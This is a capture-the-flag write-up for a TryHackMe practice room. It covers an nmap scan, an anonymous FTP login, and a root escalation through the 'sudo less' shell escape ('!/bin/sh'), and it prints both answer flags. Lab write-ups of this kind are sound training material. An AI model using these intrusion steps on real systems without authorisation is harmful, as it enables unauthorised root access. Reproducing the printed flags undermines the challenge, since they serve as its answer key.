
# Brooklyn Nine Nine - TryHackMe

## Scanning

nmap -sS -n -Pn <target> -sV -A
Found:

FTP
SSH
HTTP


FTP Anonymous Login
Bash
ftp Anonymous@10.114.150.189
Anonymous FTP login allowed.

Found file:

note_to_jake.txt
Content:

Code
From Amy,
Jake please change your password. It is too weak
User Access
Logged in as jake

Found user flag in /home/holt/user.txt:

Code
ee11cbb19052e40b07aac0ca060c23ee
Privilege Escalation
Bash
sudo -l
Result:

Code
User jake may run the following commands:
    (ALL) NOPASSWD: /usr/bin/less
Exploitation:

Bash
sudo /usr/bin/less /etc/hosts
!/bin/sh
Root Access
Bash
whoami
root

id
uid=0(root) gid=0(root) groups=0(root)
Root flag in /root/root.txt:

Code
63a9f0ea7bb98050796b649e85481845
What was found
Anonymous FTP enabled, allowed reading sensitive file.
Weak password for user jake.
less allowed with sudo NOPASSWD, allowed shell escape to root.


Risk
Misconfigurations allowed full compromise from anonymous access to root.
